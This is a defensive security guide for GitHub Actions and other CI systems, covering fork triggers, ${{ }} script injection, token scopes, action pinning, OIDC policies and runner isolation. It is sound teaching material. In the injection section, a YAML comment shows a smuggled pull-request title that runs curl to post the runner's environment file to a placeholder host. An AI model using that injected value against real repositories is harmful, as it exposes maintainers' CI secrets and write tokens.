# CI/CD and GitHub Actions

CI holds the keys to everything: deploy credentials, package publishing, write access to the repo.
The question for each workflow is: *can someone who isn't a maintainer make it run their code or
their text with those keys?*

## Triggers

- **`pull_request_target`** and **`workflow_run`** run in the context of the base repository, with
  secrets and a write-capable token, even for pull requests from forks. They are safe only if they
  never check out or execute the PR's code (no `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}`
  followed by install/build/test, no running scripts from the PR) and never put PR-controlled text
  into a shell. Prefer plain `pull_request` (no secrets for forks) and split privileged work into a
  separate workflow that consumes only artefacts, treating them as untrusted data.
- `issue_comment`, `issues`, `discussion`, `pull_request_review(_comment)` are triggered by anyone
  who can comment; same rules for their text.
- "Comment-ops" (`/deploy` in a comment) must check the commenter's permission via the API, not just
  that a comment exists.
- `workflow_dispatch` inputs are untrusted if many people can dispatch.

## Script injection via `${{ }}`

`${{ … }}` is substituted into the script text *before* the shell runs, so attacker-controlled
values become code. Untrusted sources include: `github.event.pull_request.title`/`body`/`head.ref`/`head.label`,
`github.head_ref`, `github.event.issue.title`/`body`, `github.event.comment.body`,
`github.event.review.body`, commit messages and author names, `github.event.pages.*.page_name`, and
outputs of steps that processed any of these.

```yaml
# vulnerable: a PR title like  a"; curl -d @$GITHUB_ENV https://x.test #  runs
- run: echo "Title: ${{ github.event.pull_request.title }}"

# fixed: pass through an environment variable and quote it; the shell treats it as data
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Title: $TITLE"
```

Same for `actions/github-script` (`script:` with `${{ }}` is JavaScript injection; use `process.env`
or `context`), and for values written to `$GITHUB_ENV` / `$GITHUB_OUTPUT` (a newline in untrusted
text can inject extra variables; use the delimiter syntax with a random delimiter).
Tooling: `actionlint` and `zizmor` find most of these statically.

## Token permissions

- Set `permissions:` at the workflow top level to the minimum (`contents: read`) and widen per job only
  where needed. Without it the default may be read-write for everything (depends on repo/org settings).
- Jobs that only test need no write scopes and no secrets.
- `actions/checkout` persists the token in `.git/config` by default; use `persist-credentials: false`
  when later steps run untrusted code or upload the workspace.
- Deploy and publish jobs run in a protected **environment** with required reviewers and branch
  restrictions; secrets for them live in that environment, not at repo level.

## Third-party actions and supply chain

- Pin actions to a full commit SHA (`uses: org/action@<40-char sha> # v4.1.0`), not a tag or branch
  that can move. Prefer official/verified ones; review what small community actions do.
- Same for reusable workflows from other repos, Docker images (`image@sha256:…`) and scripts fetched
  with `curl | sh` (pin a version and verify a checksum).
- Caches: a workflow triggered by untrusted code shouldn't write caches that privileged workflows
  later restore (cache poisoning). Separate cache keys by trust level.
- Artefacts from untrusted runs are untrusted input to whoever downloads them (zip slip, executed
  scripts, injected values).

## OIDC to the cloud

- Trust policies must pin the subject exactly: `repo:org/repo:ref:refs/heads/main` or
  `repo:org/repo:environment:production`. Wildcards like `repo:org/*` or a policy checking only `aud`
  let any workflow in the org (or anyone, in the worst case) assume the role.
- The role grants only what that deploy needs; separate roles for plan vs apply, staging vs production.
- Require `id-token: write` only in the job that needs it.

## Self-hosted runners

- Never on public repositories for fork PRs: the PR's code runs on your machine. If unavoidable, use
  ephemeral, isolated runners (fresh VM per job) with no network path to internal systems.
- Runners don't keep credentials, Docker sockets or cloud metadata access between jobs.

## Secrets in CI

- Masking only hides exact known values; base64 or partial forms slip into logs. Don't print env, don't
  run with `set -x` around secrets, don't upload workspaces that contain `.env` files.
- Secrets aren't passed to steps that don't need them (`env:` at the step, not the workflow).
- Long-lived cloud keys in secrets are a finding when OIDC is available; recommend switching.

## Other CI systems

The same questions apply: GitLab (`rules:` that run privileged jobs for merge requests from forks,
unprotected variables, `CI_JOB_TOKEN` scope, runner registration tokens), Jenkins (script console
access, credentials binding in untrusted builds, `Jenkinsfile` from PR branches running with
credentials), CircleCI/Buildkite (secrets exposed to forked builds setting).

## Proving it

- Traced: workflow file and line, the trigger, the untrusted field, the sink (`run:`, `script:`,
  checkout + execute), and which secrets/permissions the job has.
- Reproduced (only in a repository you own, e.g. a private fork or a scratch repo): a PR or issue
  whose title is a harmless marker like `test"; echo INJECTED-$((6*7)) #` and the run log showing
  `INJECTED-42`. Never against someone else's repository, never with a payload that touches secrets.
